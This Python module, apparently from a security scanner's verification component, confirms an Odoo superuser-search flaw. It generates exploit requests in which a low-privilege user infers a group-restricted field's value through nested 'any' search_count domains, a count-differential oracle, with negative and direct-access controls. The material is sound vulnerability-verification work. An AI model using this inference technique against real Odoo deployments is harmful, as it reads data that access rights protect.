"""The Odoo flavour of the orm verifier: a caller's search domain evaluated as superuser (``ORM_SUDO001``).

An Odoo model's ``_search`` override that hands the conditions of the caller's domain to a local callback, which
searches a sub-domain of a many2one field's comodel with ``.sudo()``, evaluates that sub-domain without the caller's
access rights: a condition on a comodel field restricted to a group the caller lacks is evaluated anyway.  The answer
the caller gets is a count, so the proof is a differential on a value the caller cannot read:

* the database's administrator stores a fresh canary number in a protected stored numeric field of the comodel, on the
  record whose id is the id of a record of the vulnerable model that another model (the hop) reaches through an
  x2many field (prepared by the Odoo adapter, ``route.extras["odoo_seed"]``);
* the attacker, an internal user with nothing but the base user group, counts the hop's records whose x2many holds a
  record of the vulnerable model whose many2one matches ``<protected field> > canary - 1``:
  ``[(<hop>, 'any', [(<m2o>, 'any', [(<protected>, '>', canary - 1)])])]`` - going through the hop is what makes
  Odoo's optimizer turn the inner ``any`` into the superuser ``any!`` the override evaluates;
* the negative control is the same count above the canary (``canary + 1``): zero;
* the other control is the attacker's own search of the protected field (``search_count`` of the comodel): denied
  with ``AccessError``, as the field's groups require.

Verified only when the exploit's count is positive, the planned sink (the superuser search in the callback) carried
this run's threshold, the negative count is zero and the direct search is denied.  The oracle kind is
``protected-field-differential``; nothing is written but the canary, as the administrator.

Python 3.9 compatible.
"""
from __future__ import annotations

from typing import Any, Dict, List, Optional

from pyspector.findings.model import FindingDescriptor
from pyspector.verify.families.base import EvalContext, EvalOutcome, PlanContext, new_plan
from pyspector.verify.models import ControlSpec, ExploitPlan, OracleEvidence, OracleSpec, RequestSpec

ORACLE_KIND = "protected-field-differential"
#: The sink family of the rule this flavour serves.
SINK_FAMILY = "odoo-sudo-search"
#: The names of the two controls.
NEGATIVE, DIRECT = "negative", "direct"


def serves(descriptor: FindingDescriptor) -> bool:
    return descriptor.sink_family == SINK_FAMILY


def static_refusal(descriptor: FindingDescriptor) -> Optional[str]:
    """Why no plan can exist from the finding alone: the override's callback compares no field (the oracle searches
    through that field), or the finding names no model."""
    odoo = descriptor.entry.odoo if descriptor.entry is not None else None
    if odoo is None or not odoo.model:
        return "the finding names no Odoo model"
    if not odoo.field:
        return "the search override's callback compares no many2one field to search through"
    return None


def _domain(hop: str, field: str, protected: str, threshold: int) -> List[Any]:
    return [[hop, "any", [[field, "any", [[protected, ">", threshold]]]]]]


def build_plans(ctx: PlanContext, verifier: Any) -> List[ExploitPlan]:
    from pyspector.verify.adapters import odoo as O

    route = ctx.active_route
    seed = route.extras.get("odoo_seed")
    if not isinstance(seed, dict):
        ctx.notes.append("odoo: %s" % (route.extras.get("odoo_unseeded")
                                       or "the database was not prepared for this search (no administrator session)"))
        return []
    model, field = str(route.extras.get("odoo_model")), str(route.extras.get("odoo_field"))
    comodel, record, hop = str(seed["comodel"]), int(seed["record"]), seed["hop"]
    attacker = seed["attacker"]
    plans: List[ExploitPlan] = []
    for protected in seed.get("protected") or []:
        if len(plans) >= ctx.limit:
            break
        name = str(protected["name"])
        canary = ctx.canary_factory.numeric()
        exploit = O.call_kw(hop["model"], "search_count", [_domain(hop["field"], field, name, canary.above)])
        negative = O.call_kw(hop["model"], "search_count", [_domain(hop["field"], field, name, canary.below)])
        direct = O.call_kw(comodel, "search_count", [[[name, ">", canary.above]]])
        params: Dict[str, Any] = {
            "tokens": [str(canary.above)],
            "canary": canary.value, "above": canary.above, "below": canary.below,
            "controls": {NEGATIVE: {"tokens": [str(canary.below)]}, DIRECT: {"tokens": [str(canary.above)]}},
            "model": model, "field": field, "comodel": comodel, "protected": name, "protected_type": protected["type"],
            "record": record, "hop": dict(hop), "attacker": attacker["login"],
            "prepared": list(seed.get("prepared") or []),
        }
        plan = new_plan(ctx, verifier=verifier, request=exploit, oracle=OracleSpec(kind=ORACLE_KIND, params=params),
                        controls=[ControlSpec(name=NEGATIVE, kind="negative", request=negative),
                                  ControlSpec(name=DIRECT, kind="negative", request=direct)],
                        shape={"payload": "superuser-subdomain", "odoo_comodel": comodel, "odoo_protected": name,
                               "odoo_hop": "%s.%s" % (hop["model"], hop["field"]), "odoo_record": str(record)})
        # the administrator stores the canary on the comodel record, then the attacker signs in
        plan.setup = [O.login(O.DATABASE, *O.ADMIN),
                      O.call_kw(comodel, "write", [[record], {name: canary.value}]),
                      O.login(O.DATABASE, attacker["login"], attacker["password"])] + list(plan.setup)
        plans.append(plan)
    if not plans:
        ctx.notes.append("odoo: %s stores no protected numeric field the oracle can use" % comodel)
    return plans


def replay_keeps(plan: ExploitPlan) -> List[str]:
    """The thresholds a replay of ``plan`` keeps: integers in its requests (the exploit's, the negative control's),
    which no text replacement reaches.  A replay starts a fresh database, so it cannot meet a value an earlier run
    stored, and the probe of the replay watches for them."""
    params = plan.oracle.params
    tokens = list(params.get("tokens") or [])
    for control in (params.get("controls") or {}).values():
        tokens.extend(control.get("tokens") or [])
    return [str(token) for token in dict.fromkeys(tokens) if str(token).isdigit()]


def _count(ctx: EvalContext) -> Any:
    from pyspector.verify.adapters.odoo import rpc_answer

    return rpc_answer(ctx.response)


def evaluate(ctx: EvalContext) -> EvalOutcome:
    params = ctx.params
    kind, value = _count(ctx)
    control = ctx.control
    data: Dict[str, Any] = {key: params.get(key) for key in ("model", "field", "comodel", "protected", "record",
                                                              "canary")}
    data["hop"] = params.get("hop")
    if control is not None and control.name == DIRECT:
        # the attacker's own search of the protected field must be refused
        denied = kind == "error" and str(value.get("name", "")).rsplit(".", 1)[-1] == "AccessError"
        detail = ("the attacker's own search of %s.%s is denied (AccessError)" % (params.get("comodel"),
                                                                                 params.get("protected"))
                  if denied else "the attacker's own search of %s.%s answered %s" % (
                      params.get("comodel"), params.get("protected"), _describe(kind, value)))
        return EvalOutcome(not denied, OracleEvidence(kind=ORACLE_KIND, observed=not denied, detail=detail,
                                                      data=dict(data, answer=_describe(kind, value))))
    threshold = params.get("below") if control is not None else params.get("above")
    count = value if kind == "result" and isinstance(value, int) and not isinstance(value, bool) else None
    data.update(threshold=threshold, count=count)
    hop = params.get("hop") or {}
    where = "%s.search_count through %s -> %s -> %s.%s > %s" % (hop.get("model"), hop.get("field"),
                                                                params.get("field"), params.get("comodel"),
                                                                params.get("protected"), threshold)
    if control is not None:
        # the same count above the canary: zero, or the differential shows nothing
        effect = count is None or count > 0
        detail = "%s answered %s" % (where, _describe(kind, value))
        return EvalOutcome(effect, OracleEvidence(kind=ORACLE_KIND, observed=effect, detail=detail, data=data))
    if count is None:
        return EvalOutcome(False, OracleEvidence(kind=ORACLE_KIND, observed=False,
                                                 detail="%s answered %s" % (where, _describe(kind, value)), data=data))
    hit = count > 0
    detail = "%s counts %d record(s): the protected value (canary %s) is above %s" % (
        where, count, params.get("canary"), threshold) if hit else "%s counts 0" % where
    notes: List[str] = []
    if hit:
        observation = ctx.observation
        if observation is None or not (observation.matched_planned_sink and observation.carries_canary):
            hit = False
            detail = "positive count but the planned superuser search did not carry this run's threshold"
        else:
            notes.append("the superuser search at %s:%s carried the threshold %s" % (observation.file, observation.line,
                                                                                    threshold))
    return EvalOutcome(hit, OracleEvidence(kind=ORACLE_KIND, observed=hit, detail=detail, data=data), notes)


def _describe(kind: str, value: Any) -> str:
    if kind == "result":
        return repr(value)[:80]
    if kind == "error":
        return "%s (%s)" % (str(value.get("name")).rsplit(".", 1)[-1], str(value.get("message"))[:120])
    return str(value)[:120]


def explain(plan: ExploitPlan) -> Optional[str]:
    params = plan.oracle.params
    hop = params.get("hop") or {}
    if not hop:
        return None
    return ("an internal user with only the base user group counts the `%s` records whose `%s` hold a `%s` record whose "
            "`%s` matches `%s > %s` - a field of `%s` restricted to groups that user lacks: the search override "
            "evaluates that sub-domain as superuser" % (hop.get("model"), hop.get("field"), params.get("model"),
                                                        params.get("field"), params.get("protected"),
                                                        params.get("above"), params.get("comodel")))


__all__ = ["ORACLE_KIND", "SINK_FAMILY", "build_plans", "evaluate", "explain", "serves", "static_refusal"]
